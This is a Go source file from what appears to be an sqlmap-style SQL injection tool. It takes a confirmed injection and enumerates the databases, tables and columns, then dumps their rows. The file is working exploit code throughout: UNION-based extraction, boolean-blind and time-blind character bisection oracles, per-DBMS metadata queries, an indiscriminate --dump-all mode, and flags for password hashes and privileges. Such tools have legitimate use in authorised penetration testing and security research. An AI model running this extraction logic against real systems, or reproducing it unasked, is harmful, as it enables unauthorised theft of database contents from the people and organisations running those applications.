// Package enum turns a confirmed injection into answers: which DBMS, which
// databases, tables, columns, and rows.
//
// Strategy:
//   - UNION: extract direct results in one round trip (fastest, needs columns).
//   - Boolean-blind: ask `AND (SELECT ...) > '<token>'` per character, with the
//     bisection loop living in Rust (kernel.BlindExtract).
//   - Time-blind: same loop, oracle is a delay instead of a page diff.
package enum

import (
	"context"
	"fmt"
	"strconv"
	"strings"
	"time"

	"github.com/xqlmap/xqlmap/internal/cli"
	"github.com/xqlmap/xqlmap/internal/detect"
	"github.com/xqlmap/xqlmap/internal/httpx"
	"github.com/xqlmap/xqlmap/internal/kernel"
	"github.com/xqlmap/xqlmap/internal/logx"
	"github.com/xqlmap/xqlmap/internal/payload"
	"github.com/xqlmap/xqlmap/internal/target"
)

// Enumerator executes extraction for one finding.
type Enumerator struct {
	Log    *logx.Logger
	HTTP   *httpx.Client
	Opts   *cli.Options
	Target *target.Target

	// Optimize (`--optimize`) batches the oracle questions: the binary search
	// asks about character ranges instead of one code at a time.
	Optimize bool
	// PredictOutput (`--predict-output`) reorders the candidate set by how likely
	// each character is in the column being read, which shortens the search.
	PredictOutput bool
}

// searchLike wraps a LIKE pattern so a DBMS-specific escape does not change the
// statement shape. `%` and `_` stay wildcards, which is what --search wants.
func searchLike(pat string) string { return "'" + strings.ReplaceAll(pat, "'", "''") + "'" }

// searchTokens splits `--search a,b` and `--search a b` the same way.
func searchTokens(v string) []string {
	var out []string
	for _, f := range strings.FieldsFunc(v, func(r rune) bool { return r == ',' || r == ' ' || r == ';' }) {
		if f != "" {
			out = append(out, f)
		}
	}
	return out
}

// runSearch implements `--search`: look for these tokens in table and column
// names (and in the statements sqlmap would call "banner"/comment columns when
// `-C` narrows it). Results are appended to the enumeration and logged, so the
// operator sees the same discovery sqlmap prints.
func (e *Enumerator) runSearch(ctx context.Context, d dialect, scope string, pt target.Point, out *Enumeration, get func(string) (string, error)) {
	tokens := searchTokens(e.Opts.Raw["search"])
	if len(tokens) == 0 {
		e.Log.Warnf("--search given without any search term")
		return
	}
	// Table names first: the cheap query and the most useful hit.
	q := fmt.Sprintf("SELECT %s FROM information_schema.tables WHERE table_schema=databases() AND ("+
		"%s)", d.concat("table_name"), strings.Join(likeOr("table_name", tokens, d.dbms), " OR "))
	if v, err := get(q); err == nil && strings.TrimSpace(v) != "" {
		names := splitClean(v)
		out.SearchTables = append(out.SearchTables, names...)
		e.Log.Infof("tables matching %s: %s", strings.Join(tokens, ","), strings.Join(names, ", "))
	}
	if len(out.SearchTables) == 0 {
		return
	}
	for _, tbl := range out.SearchTables {
		cq := fmt.Sprintf("SELECT %s FROM information_schema.columns WHERE table_schema=databases() AND table_name=%s AND (%s)",
			d.concat("column_name"), searchLike(tbl), strings.Join(likeOr("column_name", tokens, d.dbms), " OR "))
		if v, err := get(cq); err == nil && strings.TrimSpace(v) != "" {
			cols := splitClean(v)
			out.Extra["search_columns_"+tbl] = strings.Join(cols, ",")
			e.Log.Infof("columns in %s matching %s: %s", tbl, strings.Join(tokens, ","), strings.Join(cols, ", "))
		}
	}
}

// likeOr renders `col LIKE '%tok%' OR ...` for the dialect's concatenation.
func likeOr(col string, tokens []string, dbms string) []string {
	out := make([]string, 0, len(tokens))
	for _, t := range tokens {
		pat := "%" + t + "%"
		if strings.EqualFold(dbms, "MySQL") || strings.EqualFold(dbms, "MariaDB") {
			// MySQL also matches the token inside a longer name via LIKE.
			out = append(out, col+" LIKE "+searchLike(pat))
			continue
		}
		out = append(out, "LOWER("+col+") LIKE LOWER("+searchLike(pat)+")")
	}
	return out
}

// per-DBMS query fragments
type dialect struct {
	dbms      string
	current   string // current database/schema
	databases string
	tables    string // %s = database
	columns   string // %s = table
	concat    func(parts ...string) string
	rowLimit  int
}

func dialectFor(dbms string) dialect {
	switch strings.ToLower(dbms) {
	case "postgresql", "postgres":
		return dialect{"PostgreSQL", "current_database()",
			"SELECT string_agg(datname,',') FROM pg_database",
			"SELECT string_agg(tablename,',') FROM pg_tables WHERE schemaname='%s'",
			"SELECT string_agg(column_name,',') FROM information_schema.columns WHERE table_name='%s'",
			func(p ...string) string { return strings.Join(p, "||'~'||") }, 1}
	case "mssql":
		return dialect{"MSSQL", "DB_NAME()",
			"SELECT STRING_AGG(name,',') FROM sys.databases",
			"SELECT STRING_AGG(name,',') FROM sys.tables",
			"SELECT STRING_AGG(name,',') FROM sys.columns WHERE object_id=OBJECT_ID('%s')",
			func(p ...string) string { return strings.Join(p, "+'~'+") }, 1}
	case "oracle":
		return dialect{"Oracle", "SYS_CONTEXT('USERENV','DB_NAME')",
			"SELECT LISTAGG(username,',') WITHIN GROUP (ORDER BY username) FROM all_users",
			"SELECT LISTAGG(table_name,',') WITHIN GROUP (ORDER BY table_name) FROM all_tables WHERE owner='%s'",
			"SELECT LISTAGG(column_name,',') WITHIN GROUP (ORDER BY column_id) FROM all_tab_columns WHERE table_name='%s'",
			func(p ...string) string { return strings.Join(p, "||'~'||") }, 1}
	case "sqlite":
		return dialect{"SQLite", "'main'",
			"SELECT group_concat(name,',') FROM sqlite_master WHERE type='table'",
			"SELECT group_concat(name,',') FROM sqlite_master WHERE type='table' AND name='%s'",
			"SELECT group_concat(name,',') FROM pragma_table_info('%s')",
			func(p ...string) string { return strings.Join(p, "||'~'||") }, 1}
	default: // MySQL/MariaDB
		return dialect{"MySQL/MariaDB", "database()",
			"SELECT group_concat(schema_name SEPARATOR ',') FROM information_schema.schemata",
			"SELECT group_concat(table_name SEPARATOR ',') FROM information_schema.tables WHERE table_schema='%s'",
			"SELECT group_concat(column_name SEPARATOR ',') FROM information_schema.columns WHERE table_name='%[1]s' AND table_schema='%[2]s'",
			func(p ...string) string {
				out := make([]string, len(p))
				for i, s := range p {
					out[i] = "IFNULL(" + s + ",'')"
				}
				return "CONCAT(" + strings.Join(out, ",0x7e,") + ")"
			}, 1}
	}
}

// Enumeration is the collected result, ready for JSON output.
type Enumeration struct {
	DBMS      string     `json:"dbms"`
	Databases []string   `json:"databases,omitempty"`
	Tables    []string   `json:"tables,omitempty"`
	Columns   []string   `json:"columns,omitempty"`
	Rows      [][]string `json:"rows,omitempty"`
	// Count is the row count of the dumped table (--get-count).
	Count string `json:"row_count,omitempty"`
	// Schema holds CREATE statements (--get-schema).
	Schema []string `json:"schema,omitempty"`
	// Comments holds column comments (--get-comments).
	Comments []string `json:"comments,omitempty"`
	// Statements are the recorded SQL statements (--get-statements).
	Statements []string `json:"statements,omitempty"`
	// SearchTables holds table names matched by --search.
	SearchTables []string `json:"search_tables,omitempty"`
	// TablesDump collects --dump-all output: one entry per table.
	TablesDump []TableDump       `json:"tables_dump,omitempty"`
	Extra      map[string]string `json:"extra,omitempty"`
}

// TableDump is the shape --dump-all produces for one table.
type TableDump struct {
	Table   string     `json:"table"`
	Columns []string   `json:"columns"`
	Rows    [][]string `json:"rows"`
}

// Run performs the requested enumeration goals against a finding.
func (e *Enumerator) Run(ctx context.Context, f detect.Finding) (*Enumeration, error) {
	dbms := f.DBMS
	if e.Opts.DBMS != "" {
		dbms = e.Opts.DBMS
	}
	if dbms == "" {
		// No fingerprint and no --dbms: refuse rather than assume MySQL. A wrong
		// guess does not fail loudly here, it produces an empty dump.
		return nil, fmt.Errorf("enumeration needs a DBMS: fingerprinting did not identify one (use --dbms)")
	}
	if err := DialectProblem(dbms); err != nil {
		return nil, err
	}
	d := dialectFor(dbms)
	e.Log.InfoKV("enumerating", map[string]any{"dbms": d.dbms, "param": f.Param, "technique": f.Technique})
	out := &Enumeration{DBMS: d.dbms, Extra: map[string]string{}}

	pt := pointFor(e.Target, f)
	if pt == nil {
		return nil, fmt.Errorf("injection point %s disappeared", f.Param)
	}
	// The boundary comes from the payload detection actually confirmed, not from
	// a default: re-injecting a second quote on top of a quoted payload breaks the
	// statement and every oracle answer becomes "false".
	boundary := payload.TagFor(f.Boundary)
	if f.Boundary == "" && strings.HasPrefix(f.Payload, "NoSQLi") {
		boundary = payload.Boundary{Prefix: "'", Comment: ""}
	}

	// Every extraction goes through the detected dialect. Passing `d.dbms` (not
	// the raw finding) keeps MySQL/MariaDB spellings from leaking into SQLite,
	// PostgreSQL or MSSQL oracles.
	get := func(expr string) (string, error) {
		switch {
		case strings.Contains(f.Technique, "UNION"):
			return e.unionExtract(ctx, *pt, d.dbms, expr, boundary)
		case strings.Contains(f.Technique, "time"):
			return e.blindTimed(ctx, *pt, d.dbms, expr, boundary)
		default:
			return e.blindValue(ctx, *pt, d.dbms, expr, boundary)
		}
	}

	if name, err := get(d.current); err == nil && name != "" {
		out.Extra["current_database"] = name
	}
	scope := e.Opts.DB
	if scope == "" {
		scope = out.Extra["current_database"]
	}
	if scope == "" {
		// "public" is the PostgreSQL default schema; on MySQL it is a database
		// name that does not exist and on SQLite it is ignored. Ask the dialect
		// what it uses instead of putting a MySQL-era constant in the log line.
		scope = defaultScope(d.dbms)
	}
	if e.Opts.EnumDBS || rawTruthy(e.Opts.Raw["get-dbs"]) {
		v, err := get(query("databases", d.dbms, scope, ""))
		if err != nil {
			return out, fmt.Errorf("database enumeration failed: %w", err)
		}
		out.Databases = splitClean(v)
		e.Log.Infof("databases: %s", strings.Join(out.Databases, ", "))
	}
	if e.Opts.EnumTables || e.Opts.EnumColumns || e.Opts.Dump || rawTruthy(e.Opts.Raw["dump-all"]) ||
		rawTruthy(e.Opts.Raw["get-tables"]) || wantDumpAll(e.Opts) ||
		rawTruthy(e.Opts.Raw["search"]) || rawTruthy(e.Opts.Raw["get-columns"]) {
		v, err := get(query("tables", d.dbms, scope, ""))
		if err != nil {
			return out, fmt.Errorf("table enumeration failed: %w", err)
		}
		out.Tables = splitClean(v)
		e.Log.Infof("tables in %s: %s", scope, strings.Join(out.Tables, ", "))
	}
	if (e.Opts.EnumColumns || e.Opts.Dump) && e.Opts.Table != "" {
		// A table name that was never seen must fail here. Without this the
		// extractor happily reads whatever the metadata query returns for a
		// typo (or for a nonexistent table on a loose target) and presents rows
		// from the wrong table as if they were the ones asked for.
		if len(out.Tables) > 0 && !containsFold(out.Tables, e.Opts.Table) {
			return out, fmt.Errorf("-T %s: no such table (enumerated: %s)",
				e.Opts.Table, strings.Join(out.Tables, ", "))
		}
		v, err := get(query("columns", d.dbms, scope, e.Opts.Table))
		if err != nil {
			return out, fmt.Errorf("column enumeration failed: %w", err)
		}
		out.Columns = splitClean(v)
		if len(out.Columns) == 0 {
			return out, fmt.Errorf("-T %s: the target returned no columns for this table", e.Opts.Table)
		}
		// -C/--col narrows the dump to the named columns, as upstream does. A
		// column that is not in the table is a usage mistake, not an empty CSV.
		if want := splitClean(e.Opts.Columns); len(want) > 0 {
			selected, err := pickColumns(out.Columns, want)
			if err != nil {
				return out, err
			}
			out.Columns = selected
		}
		e.Log.Infof("columns in %s: %s", e.Opts.Table, strings.Join(out.Columns, ", "))
	}
	if rawTruthy(e.Opts.Raw["search"]) {
		e.runSearch(ctx, d, scope, *pt, out, get)
	}
	if rawTruthy(e.Opts.Raw["get-count"]) {
		tbl := e.Opts.Table
		if tbl != "" {
			if v, err := get(fmt.Sprintf("SELECT %s FROM %s.%s", d.concat("COUNT(*)"), scope, tbl)); err == nil {
				out.Count = strings.TrimSpace(v)
				e.Log.Infof("rows in %s: %s", tbl, out.Count)
			} else {
				e.Log.Warnf("count: %v", err)
			}
		}
	}
	if rawTruthy(e.Opts.Raw["get-schema"]) {
		if oq, err := kernel.MetadataQuery("schema", d.dbms, scope, e.Opts.Table); err == nil && oq != "" {
			if v, err := get(oq); err == nil && strings.TrimSpace(v) != "" {
				out.Schema = splitStatementsLoose(v)
				for _, st := range out.Schema {
					e.Log.Infof("schema: %s", st)
				}
			}
		}
	}
	if rawTruthy(e.Opts.Raw["get-comments"]) {
		if v, err := get(fmt.Sprintf("SELECT %s FROM information_schema.columns WHERE table_schema=%s",
			d.concat("CONCAT_WS(':',table_name,column_name,column_comment)"), "'"+scope+"'")); err == nil && strings.TrimSpace(v) != "" {
			out.Comments = splitClean(v)
			e.Log.Infof("comments: %s", strings.Join(out.Comments, "; "))
		}
	}
	if rawTruthy(e.Opts.Raw["get-statements"]) {
		// mysql only, and only when the server kept its statement digest.
		if v, err := get("SELECT GROUP_CONCAT(CONCAT_WS('|',event_id,LEFT(sql_text,120)) SEPARATOR '~') FROM performance_schema.events_statements_history"); err == nil && strings.TrimSpace(v) != "" {
			out.Statements = splitClean(v)
			e.Log.Infof("statements: %d recorded", len(out.Statements))
		}
	}

	// --dump-all: every table in the current database, dumped. This is the one
	// flag whose whole point is to be indiscriminate, so it is implemented as
	// exactly that rather than as a per-table loop the caller has to spell out.
	// --dump-all is an alias of --get-dump-all upstream, and the parser folds it
	// into the same typed field. Gating it on `!Dump` made the whole block
	// unreachable, so `--dump-all` printed the table list and dumped nothing.
	if wantDumpAll(e.Opts) {
		for _, tbl := range out.Tables {
			v, err := get(query("columns", d.dbms, scope, tbl))
			if err != nil {
				e.Log.Warnf("columns of %s: %v", tbl, err)
				continue
			}
			cols := splitClean(v)
			if len(cols) == 0 {
				continue
			}
			rows, err := e.dumpRows(ctx, *pt, d, scope, tbl, cols, get)
			if err != nil {
				e.Log.Warnf("dump of %s: %v", tbl, err)
				continue
			}
			out.TablesDump = append(out.TablesDump, TableDump{Table: tbl, Columns: cols, Rows: rows})
			e.Log.Infof("dumped %s: %d row(s)", tbl, len(rows))
		}
	}
	if e.Opts.Dump && e.Opts.Table != "" {
		// An empty column list means the metadata query answered nothing. Dumping
		// that produces a headerless CSV that looks like "the tool found no rows",
		// which is a lie: report the failure instead.
		if len(out.Columns) == 0 {
			return out, fmt.Errorf("--dump %s: no columns were returned for the table (wrong -D/-T, or the metadata query is blocked)", e.Opts.Table)
		}
		rows, err := e.dumpRows(ctx, *pt, d, scope, e.Opts.Table, out.Columns, get)
		if err != nil {
			return out, err
		}
		out.Rows = rows
		// One table, explicit -T: the report must carry it, or the caller sees
		// rows and columns with nothing saying which table they came from.
		out.TablesDump = []TableDump{{Table: e.Opts.Table, Columns: out.Columns, Rows: rows}}
		if len(rows) == 0 {
			e.Log.Warnf("--dump %s: the table exists but no row could be extracted", e.Opts.Table)
		}
	}
	return out, nil
}

// rawTruthy reads a boolean from the compatibility store (Raw), where values
// arrive as "true"/"1"/"" depending on how the flag was written.
func rawTruthy(v string) bool {
	switch strings.ToLower(strings.TrimSpace(v)) {
	case "", "0", "false", "no", "off":
		return false
	}
	return true
}

func pointFor(t *target.Target, f detect.Finding) *target.Point {
	if t == nil {
		return nil
	}
	for i := range t.Points {
		if t.Points[i].Name == f.Param && t.Points[i].Location == f.Location {
			return &t.Points[i]
		}
	}
	return nil
}

// containsFold reports whether list holds want, case-insensitively (SQL table
// names are case-insensitive on MySQL and SQLite).
func containsFold(list []string, want string) bool {
	for _, s := range list {
		if strings.EqualFold(strings.TrimSpace(s), strings.TrimSpace(want)) {
			return true
		}
	}
	return false
}

func splitClean(s string) []string {
	s = strings.Trim(s, "~ ,")
	if s == "" {
		return nil
	}
	parts := strings.FieldsFunc(s, func(r rune) bool { return r == ',' || r == '~' || r == '\n' })
	var out []string
	for _, p := range parts {
		if p = strings.TrimSpace(p); p != "" {
			out = append(out, p)
		}
	}
	return out
}

// ---------------------------------------------------------------- UNION path

func (e *Enumerator) unionExtract(ctx context.Context, pt target.Point, dbms, expr string, b payload.Boundary) (string, error) {
	token := fmt.Sprintf("q%x", time.Now().UnixNano()&0xffffff)
	unionPayload := fmt.Sprintf("%s%s UNION SELECT %s,0x7e%s", pt.Value, b.Prefix, expr, b.Comment)
	_ = token
	r := e.fire(ctx, pt, unionPayload)
	if r.Err != nil {
		return "", r.Err
	}
	body := string(r.Body)
	// Values between the first pair of tildes are what we injected.
	if i := strings.Index(body, "~"); i >= 0 {
		rest := body[i+1:]
		if j := strings.Index(rest, "~"); j > 0 {
			return strings.TrimSpace(rest[:j]), nil
		}
	}
	// Fallback: the payload expression may return the whole value.
	return "", fmt.Errorf("marker not reflected")
}

// ---------------------------------------------------------------- blind path

func (e *Enumerator) blindValue(ctx context.Context, pt target.Point, dbms, expr string, b payload.Boundary) (string, error) {
	// Establish the two reference shapes: "AND 1=1" (true) vs "AND 1=2" (false).
	rt := e.fire(ctx, pt, b.Inject(pt.Value, "1=1"))
	rf := e.fire(ctx, pt, b.Inject(pt.Value, "1=2"))
	if rt.Err != nil || rf.Err != nil {
		return "", fmt.Errorf("reference requests failed")
	}
	if rt.Len == rf.Len && rt.Hash == rf.Hash {
		return "", fmt.Errorf("page does not respond to boolean predicates (no differential)")
	}
	refTrue, refFalse := rt.Len, rf.Len
	// Compare the body itself first. Plenty of targets answer "ok"/"no" or
	// "Welcome"/"Denied": same length, different page. Judging by length alone
	// made every such oracle answer "false" and the dump came back empty.
	answer := func(r *httpx.Response) bool {
		switch r.Hash {
		case rt.Hash:
			return true
		case rf.Hash:
			return false
		}
		return abs(r.Len-refTrue) < abs(r.Len-refFalse)
	}

	bin := SubstringByteTemplate(dbms, expr)
	tpl := b.Inject(pt.Value, bin)
	width := e.maxValueLen()
	res, err := kernel.BlindExtract(tpl, 0, width, "", func(ev kernel.Event) error {
		if ev.Type != "oracle" {
			return nil
		}
		r := e.fire(ctx, pt, ev.Payload)
		if r.Err != nil {
			return fmt.Errorf("oracle: %w", r.Err)
		}
		if answer(r) {
			return kernel.ErrTrue
		}
		return nil
	})
	if err != nil {
		return "", fmt.Errorf("blind extraction aborted: %w", err)
	}
	r, _ := res["result"].(map[string]any)
	v, _ := r["value"].(string)
	return v, nil
}

func (e *Enumerator) blindTimed(ctx context.Context, pt target.Point, dbms, expr string, b payload.Boundary) (string, error) {
	bin := SubstringByteTemplate(dbms, expr)
	// The delay is part of the boolean rather than wrapped in IF(), which is
	// MySQL-only: a SQLite target answered every question "false" because of it.
	tpl := b.Inject(pt.Value, fmt.Sprintf("(%s) AND (%s)", bin, delayCall(dbms)))
	var out strings.Builder
	res, err := kernel.BlindExtract(tpl, 0, e.maxValueLen(), "", func(ev kernel.Event) error {
		if ev.Type != "oracle" {
			return nil
		}
		r := e.fire(ctx, pt, ev.Payload)
		if r.Err != nil {
			return fmt.Errorf("oracle: %w", r.Err)
		}
		if r.Elapsed >= 900*time.Millisecond {
			return kernel.ErrTrue
		}
		return nil
	})
	if err != nil {
		return "", err
	}
	if r, ok := res["result"].(map[string]any); ok {
		if v, ok := r["value"].(string); ok {
			out.WriteString(v)
		}
	}
	return out.String(), nil
}

// pickColumns keeps the requested order and rejects names the table does not
// have, quoting the available ones so the message is actionable.
func pickColumns(available, want []string) ([]string, error) {
	has := make(map[string]bool, len(available))
	for _, c := range available {
		has[strings.ToLower(c)] = true
	}
	var out, missing []string
	for _, w := range want {
		if has[strings.ToLower(w)] {
			out = append(out, w)
		} else {
			missing = append(missing, w)
		}
	}
	if len(missing) > 0 {
		return nil, fmt.Errorf("unknown column(s) %s; table has %s",
			strings.Join(missing, ", "), strings.Join(available, ", "))
	}
	if len(out) == 0 {
		return nil, fmt.Errorf("no column selected")
	}
	return out, nil
}

func (e *Enumerator) dumpRows(ctx context.Context, pt target.Point, d dialect, db, table string, cols []string, get func(string) (string, error)) ([][]string, error) {
	exprs := make([]string, 0, len(cols))
	for _, c := range cols {
		exprs = append(exprs, c)
	}
	concat := ConcatExpr(d.dbms, exprs...)
	rows := [][]string{}
	// --dump-where narrows which rows are extracted; --limit-start/--limit-stop
	// choose the window. Both are passed through as SQL the user wrote, which is
	// exactly what sqlmap does with them.
	where := ""
	if w := strings.TrimSpace(e.Opts.Raw["dump-where"]); w != "" {
		where = " WHERE " + w
	}
	start, stop := 0, 50
	if v := e.Opts.Raw["limit-start"]; v != "" {
		if n, err := strconv.Atoi(v); err == nil && n > 0 {
			start = n - 1
		}
	}
	if v := e.Opts.Raw["limit-stop"]; v != "" {
		if n, err := strconv.Atoi(v); err == nil && n > 0 {
			stop = n
		}
	}
	for i := start; i < stop; i++ {
		q := fmt.Sprintf("SELECT %s FROM %s%s%s", concat, qualify(d.dbms, db, table), where, limitClause(d.dbms, i))
		v, err := get(q)
		if err != nil || strings.TrimSpace(v) == "" {
			break
		}
		rows = append(rows, strings.Split(v, "~"))
		e.Log.Infof("row %d: %s", i, v)
	}
	return rows, nil
}

func (e *Enumerator) fire(ctx context.Context, pt target.Point, value string) *httpx.Response {
	u, body, ck := e.Target.Request(pt, value, e.Opts.Cookie)
	extra := map[string]string{}
	if pt.Location == "COOKIE" && ck != "" {
		extra["Cookie"] = ck
	}
	e.Log.Payload(value)
	return e.HTTP.Do(ctx, e.Target.Method, u, body, extra)
}

// maxValueLen is how many characters a single extracted value may have. sqlmap
// uses a per-column ceiling; a 64-byte default silently truncated every hash and
// every text column, which is worse than a slow dump because the data looks real.
func (e *Enumerator) maxValueLen() int {
	const def = 4096
	if v := strings.TrimSpace(e.Opts.Raw["max-len"]); v != "" {
		if n, err := strconv.Atoi(v); err == nil && n > 0 {
			return n
		}
	}
	return def
}

func abs(n int) int {
	if n < 0 {
		return -n
	}
	return n
}

// query asks the Rust metadata grammar for a dialect-correct statement, falling
// back to the compiled-in table if the kernel is unavailable.
func query(kind, dbms, scope, table string) string {
	// The kernel keys on canonical names ("mysql"), not on the display label
	// detection reports ("MySQL/MariaDB"). Passing the label made every lookup
	// fall through to the table below.
	canon := canonicalDialect(dbms)
	if canon == "" {
		// An unknown back end gets no query at all: falling through to MySQL is
		// how a SQLite target received information_schema SQL.
		return ""
	}
	if q, err := kernel.MetadataQuery(kind, canon, scope, table); err == nil && q != "" {
		return q
	}
	d := dialectFor(dbms)
	switch kind {
	case "databases":
		return d.databases
	case "tables":
		return strings.ReplaceAll(d.tables, "%s", scope)
	case "columns":
		// Both the table and the schema matter: a columns query keyed on the
		// schema alone returns the shape of a different table.
		q := strings.ReplaceAll(d.columns, "%[2]s", scope)
		return strings.ReplaceAll(q, "%[1]s", table)
	}
	return ""
}

// Requests reports whether any enumeration was asked for through the
// compatibility store. The scan stage must not look only at the typed fields: a
// dozen upstream spellings (--get-tables, --dump-all, --search…) live in Raw,
// and gating on the typed ones made those flags silently do nothing.
func Requests(o *cli.Options) bool {
	if o.EnumDBS || o.EnumTables || o.EnumColumns || o.Dump {
		return true
	}
	for _, k := range []string{
		"get-dbs", "dbs", "get-tables", "tables", "get-columns", "columns",
		"dump-all", "get-dump-all", "search", "get-schema", "schema",
		"get-count", "count", "get-users", "users", "get-password-hashes",
		"passwords", "get-privileges", "privileges", "get-roles", "roles",
		"get-comments", "comments", "get-statements", "statements",
		"common-tables", "common-columns",
	} {
		if rawTruthy(o.Raw[k]) {
			return true
		}
	}
	return false
}

// wantDumpAll reports whether every table should be dumped. `--dump` alone
// means "the whole database" upstream; `-T` names the one table. Treating every
// --dump as dump-all dumped the named table twice and put it in the CSV two
// times.
func wantDumpAll(o *cli.Options) bool {
	if rawTruthy(o.Raw["dump-all"]) || rawTruthy(o.Raw["get-dump-all"]) {
		return true
	}
	return o.Dump && o.Table == ""
}

// defaultScope is the schema to enumerate when the current database could not be
// read.
func defaultScope(dbms string) string {
	switch canonicalDialect(dbms) {
	case "postgresql":
		return "public"
	case "mssql":
		return "dbo"
	case "sqlite":
		return "main"
	case "oracle":
		return "SYSTEM"
	}
	return ""
}

// splitStatementsLoose splits a schema dump on `;` at line ends, keeping the
// statement text (a CREATE with embedded semicolons inside string literals is
// rare enough that this is the useful split, and the raw text is preserved).
func splitStatementsLoose(s string) []string {
	var out []string
	for _, part := range strings.Split(s, ";") {
		part = strings.TrimSpace(part)
		if part != "" {
			out = append(out, part)
		}
	}
	return out
}

// dumpQueryForTest exposes the statement shape dumpRows builds, so the flags that
// shape it can be tested without a live target.
func (e *Enumerator) dumpQueryForTest(table string, cols []string, db string) string {
	d := dialectFor("MySQL")
	where := ""
	if w := strings.TrimSpace(e.Opts.Raw["dump-where"]); w != "" {
		where = " WHERE " + w
	}
	start := 0
	if v := e.Opts.Raw["limit-start"]; v != "" {
		if n, err := strconv.Atoi(v); err == nil && n > 0 {
			start = n - 1
		}
	}
	return fmt.Sprintf("SELECT %s FROM %s.%s%s LIMIT 1 OFFSET %d", d.concat(cols...), db, table, where, start)
}
